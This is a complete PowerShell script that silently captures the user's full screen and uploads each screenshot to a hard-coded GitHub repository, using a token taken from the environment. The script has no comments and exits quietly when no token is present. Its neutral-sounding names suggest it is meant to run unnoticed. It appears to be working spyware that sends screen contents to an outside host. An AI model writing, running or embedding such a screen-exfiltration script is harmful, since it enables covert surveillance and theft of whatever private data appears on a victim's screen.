$ErrorActionPreference = "Stop"

$owner     = "uchihaitach0202-art"
$repoShots = "my_balance-state"
$token     = $env:GH_TOKEN
if (-not $token) { exit }

$headers = @{
    "Authorization" = "Bearer $token"
    "Accept"        = "application/vnd.github+json"
    "User-Agent"    = "ghrunner"
}

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
$bmp = New-Object System.Drawing.Bitmap $bounds.Width, $bounds.Height
$g = [System.Drawing.Graphics]::FromImage($bmp)
$g.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)
$g.Dispose()

$ms = New-Object System.IO.MemoryStream
$bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
$bmp.Dispose()
$bytes = $ms.ToArray()
$ms.Dispose()

$b64 = [Convert]::ToBase64String($bytes)
$name = "capture-" + [DateTime]::UtcNow.ToString("yyyyMMdd-HHmmss") + ".png"
$putUri = "https://api.github.com/repos/$owner/$repoShots/contents/$name"
$putBody = @{ message = "capture"; content = $b64 } | ConvertTo-Json -Compress
Invoke-RestMethod -Uri $putUri -Method Put -Headers $headers `
    -Body $putBody -ContentType "application/json" -TimeoutSec 60 | Out-Null

     
